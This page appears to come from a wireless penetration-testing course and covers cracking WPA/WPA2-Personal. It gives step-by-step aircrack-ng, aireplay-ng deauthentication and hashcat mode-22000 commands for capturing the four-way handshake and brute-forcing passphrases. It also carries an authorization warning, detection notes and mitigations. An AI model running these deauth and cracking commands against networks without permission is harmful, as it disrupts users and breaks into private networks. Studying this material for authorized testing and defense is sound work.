# WPA and WPA2 Cracking

Part of the [WPA/WPA2 Cracking](Readme.md) module. Against WPA/WPA2-Personal you are not breaking the protocol — you are capturing the four-way handshake and brute-forcing the passphrase offline against a wordlist.

> **Warning:** Capturing handshakes and cracking passphrases is only lawful against networks you own or are explicitly authorized to test. Deauthentication frames also disrupt legitimate users. Get written scope before running any command on this page.

## Overview

- WPA (Wi-Fi Protected Access) was introduced to fix the weaknesses of WEP. Unlike WEP, WPA uses **dynamic encryption keys**, meaning each packet is encrypted with a unique key. This prevents attacks based on IV reuse.

- WPA2 improves upon WPA by using the **CCMP (Counter Mode with Cipher Block Chaining Message Authentication Code Protocol)** encryption algorithm, which is more secure than the TKIP used in WPA.

### Key Differences

- WEP: Static key, weak IV → easily crackable

- WPA: Uses TKIP, dynamic keys  

- WPA2: Uses CCMP (AES-based), stronger security  

---

## Theory

WPA/WPA2-PSK (Pre-Shared Key) derives all session encryption from a single shared secret, the passphrase. The chain is:

- **PSK / PMK** — the passphrase and SSID are run through PBKDF2 (4096 iterations of HMAC-SHA1) to produce a 256-bit **Pairwise Master Key (PMK)**. The PMK is the same for every session on a given SSID + passphrase, which is what makes precomputed tables possible.
- **PTK** — during association, the client and AP exchange nonces (ANonce, SNonce) and MAC addresses in the four-way handshake, then combine them with the PMK to derive a per-session **Pairwise Transient Key (PTK)**.
- **MIC** — messages 2, 3, and 4 of the handshake carry a **Message Integrity Code** computed with part of the PTK. The MIC is the value an attacker attacks offline: for each candidate passphrase, recompute PMK → PTK → MIC and compare against the captured MIC. A match reveals the passphrase.

> **Note:** The handshake never transmits the passphrase or the PMK. That is why passive packet collection (unlike WEP IV harvesting) yields nothing useful — you must capture the four-way handshake, then attack the passphrase offline.

## How It Works

The attack has four stages, mirrored by the command sections below:

1. **Monitor mode** — put the adapter into monitor mode so it can capture 802.11 management/EAPOL frames from other stations.
2. **Locate the target** — scan to obtain the BSSID, channel, and ESSID, then lock airodump-ng onto that channel and BSSID to write a capture file.
3. **Force a handshake** — deauthenticate an associated client so it reassociates, replaying the four-way handshake into your capture. (You can also wait passively for a natural reconnect.)
4. **Crack offline** — feed the `.cap` to aircrack-ng or convert to a Hashcat mode-22000 hash and brute-force the passphrase with a wordlist and/or GPU.

Capture quality is binary: airodump-ng prints `WPA handshake: <BSSID>` in the top-right of its header once a valid handshake is recorded. Everything after that is wordlist strength and compute.

---

## WPA/WPA2 Cracking Concept

- Capturing normal data packets is not useful in WPA/WPA2 cracking because they do not reveal key information.

- The only useful data is the **4-way handshake**, which occurs when a client connects to the Access Point.

### Requirements

- Capture the handshake  

- Wordlist (dictionary attack)  

---

## Capturing the Handshake

- Step 1: Enable Monitor Mode

```bash
airmon-ng start wlan0
```

- Step 2: Scan Networks

```bash
airodump-ng wlan0mon
```

- Identify:

	- BSSID

	- Channel

	- ESSID


-  Step 3: Capture Target Network

```bash
airodump-ng --channel [channel] --bssid [bssid] --write [file-name] wlan0mon
```

> Example:

```bash
airodump-ng --channel 1 --bssid 50:D4:F7:47:82:46 --write AI-Test wlan0mon
```

- Step 4: Force Handshake (Deauthentication Attack)

```bash
aireplay-ng --deauth [count] -a [AP_MAC] -c [CLIENT_MAC] wlan0mon
```

> Example:

```bash
aireplay-ng --deauth 0 -a 50:D4:F7:47:82:46 wlan0mon
```

> Alternative:

```bash
aireplay-ng -0 0 -a 50:D4:F7:47:82:46 wlan0mon
```

- This forces connected clients to reconnect, generating the handshake.

> **Tip:** `--deauth 0` runs continuously. Sending a small burst (e.g. `--deauth 5`) targeted at a single client with `-c <CLIENT_MAC>` is stealthier and less likely to knock every user off the network for the duration of the test.

---

## Cracking the Handshake

```bash
aircrack-ng [file-name].cap -w [wordlist]
```

> Example:

```bash
aircrack-ng AI-Test-01.cap -w /usr/share/wordlists/rockyou.txt
```

---

## Faster Cracking Using Rainbow Tables

> Computing the PMK (Pairwise Master Key) is slow. To optimize:

- Step 1: Create Database and Import Wordlist

```bash
airolib-ng db-AI-Test--import passwd /usr/share/wordlists/rockyou.txt
```

- Step 2: Import ESSID

```bash
echo "AI-Test" > essid-AI-Test
```

```bash
airolib-ng db-AI-Test --import essid essid-AI-Test
```

- Step 3: Compute PMK

```bash
airolib-ng db-AI-Test --batch
```

- Step 4: Use Precomputed Data

```bash
aircrack-ng -r db-AI-Test AI-Test-01.cap
```

> **Note:** The PMK is bound to the ESSID, so a precomputed table only accelerates cracking for that exact network name. A table built for `AI-Test` is useless against an AP named `linksys`.

---

## Faster Cracking Using GPU (Hashcat)

- Install hcxtools

```bash
git clone https://github.com/ZerBea/hcxtools.git
```

```bash
cd /opt/hcxtools
```

```bash
make -j $(nproc)
```

```bash
make install PREFIX=/usr/local
```


- Convert Capture File

```bash
hcxpcapngtool AI-Test-01.cap -o AI-Test.hc22000
```

- Crack Using Hashcat

```bash
hashcat -m 22000 -o cracked.txt output.hc22000 /opt/rockyou.txt
```

```bash
hashcat -m 22000 AI-Test.hc22000 /opt/password.txt --show
```

---

## Finding Hidden Access Points (Hidden ESSID)

```bash
airmon-ng start wlan0
```

```bash
airodump-ng wlan0mon
```

```bash
airodump-ng --channel 1 --bssid 50:D4:F7:47:82:46 --write /tmp/ai3 wlan0mon
```

- Deauthentication forces clients to reconnect

```bash
aireplay-ng --deauth 0 -a 50:D4:F7:47:82:46 wlan0mon
```

- ESSID becomes visible in capture


---

## Additional Conversion and Cracking

```bash
cap2hccapx.bin ai3-01.cap ai3-01.hccapx
```

```bash
hashcat -m 22000 -o cracked.txt output.hc22000 /opt/rockyou.txt
```

---

## Key Points

- WPA/WPA2 cannot be cracked via packet collection alone

- Handshake capture is mandatory

- Success depends on wordlist quality

- GPU cracking significantly improves speed

- WPS can bypass WPA/WPA2 security if enabled


---

## Summary

WPA/WPA2 cracking relies on capturing the 4-way handshake and performing a dictionary or brute-force attack. Unlike WEP, it does not depend on packet volume but on password strength. Weak passwords can be cracked quickly, while strong passwords remain secure.

## Best Practices

- **Confirm the handshake before you stop capturing.** Watch the airodump-ng header for `WPA handshake:` — leaving before it appears wastes the entire cracking effort.
- **Verify the capture offline** with `aircrack-ng file.cap` (it reports how many valid handshakes it found) before committing GPU hours to it.
- **Prefer mode 22000 / hcxpcapngtool** over the deprecated `.hccapx` (`cap2hccapx`) format on current Hashcat versions.
- **Curate wordlists** — start with `rockyou.txt`, then apply targeted rules (`--rules-file best64.rule`) or generate site-specific candidates rather than blindly running huge lists.
- **Precompute per-ESSID PMK tables** only when you will attack the same SSID repeatedly; otherwise the setup cost outweighs the saving.
- **Deauth surgically** — target one client with a short burst rather than a network-wide continuous flood to limit collateral disruption.

## Security Considerations

WPA2-PSK's weakness is entirely the passphrase. A long, random passphrase makes offline cracking computationally infeasible; a dictionary word or short numeric string falls in seconds.

**Detection (blue team)**

- **Deauthentication floods** are the loudest signal. A [WIDS](../Enterprise-Wireless-Security-and-Reporting/Wireless-Intrusion-Detection-Systems.md) (e.g. Kismet) flags bursts of deauth/disassociation management frames and clients that reassociate repeatedly.
- Unexpected devices in **monitor mode** and sudden reassociation storms in AP logs indicate handshake harvesting in progress.

**Mitigation**

- Use a **long, high-entropy passphrase** (15+ random characters) so no wordlist or precomputed table is practical.
- Deploy **WPA3-SAE** where supported — its Dragonfly handshake resists offline dictionary attacks even against weak passwords.
- Enable **802.11w (Protected Management Frames)** to cryptographically protect deauth/disassociation frames and neutralise the deauth-to-force-handshake step.
- Enterprises should move to **WPA2/WPA3-Enterprise (802.1X/EAP)** so there is no shared PSK to capture and crack.

## Troubleshooting

| Symptom | Cause / Fix |
| --- | --- |
| No `WPA handshake:` message ever appears | No client reconnected. Ensure a client is associated, target it with `-c <CLIENT_MAC>`, and confirm airodump-ng is locked to the correct `--channel`. |
| `airmon-ng` shows the interface but capture is empty | Another process (NetworkManager/wpa_supplicant) is interfering. Run `airmon-ng check kill` first. |
| aircrack-ng reports "No valid handshakes found" | Capture is incomplete or corrupt — recapture, or the `.cap` only has beacons. Verify with `aircrack-ng file.cap`. |
| Passphrase not found after full wordlist | Passphrase is not in the list. Try larger/targeted wordlists, rules, or mask attacks — the handshake is fine, the dictionary is not. |
| `hcxpcapngtool` outputs nothing / empty hash | No EAPOL messages in the capture, or an outdated hcxtools build. Rebuild from source and recapture a clean handshake. |
| Deauth has no effect on the client | Target uses 802.11w (PMF) — deauth frames are protected. Wait for a natural reconnect or pivot to a [PMKID](../Advanced-WPA-TKIP-and-WPA3-Attacks/WPA3-and-PMKID-Attacks.md) capture. |

## References

- [Aircrack-ng — Cracking WPA/WPA2](https://www.aircrack-ng.org/doku.php?id=cracking_wpa)
- [Hashcat — WPA/WPA2 (mode 22000)](https://hashcat.net/wiki/doku.php?id=cracking_wpawpa2)
- [hcxtools / hcxpcapngtool (ZerBea)](https://github.com/ZerBea/hcxtools)
- [IEEE 802.11i — RSN / four-way handshake](https://standards.ieee.org/ieee/802.11i/3127/)

## Related
- [WPA/WPA2 Cracking](Readme.md) — parent module
- [Four-Way-Handshake-Capture](Four-Way-Handshake-Capture.md) — capturing the EAPOL handshake needed for offline cracking
- [WEP-Cracking](../WEP-Cracking-Techniques/WEP-Cracking.md) — contrasting legacy WEP attack
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — tool used to capture and crack the handshake
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — forcing reconnects to capture the 4-way handshake
- [Dictionary-Attacks](Dictionary-Attacks.md) — dictionary/brute-force cracking of the captured handshake
- [Hashcat-WPA-WPA2-Cracking](../Cowpatty-and-Hash-Table-Attacks/Hashcat-WPA-WPA2-Cracking.md) — GPU-accelerated cracking with Hashcat mode 22000
- [WPA3-and-PMKID-Attacks](../Advanced-WPA-TKIP-and-WPA3-Attacks/WPA3-and-PMKID-Attacks.md) — clientless PMKID capture and modern WPA3/Dragonblood attacks
- [Wireless-Penetration-Testing](../Introduction-to-Wireless-Networks/Wireless-Penetration-Testing.md) — overall wireless testing methodology
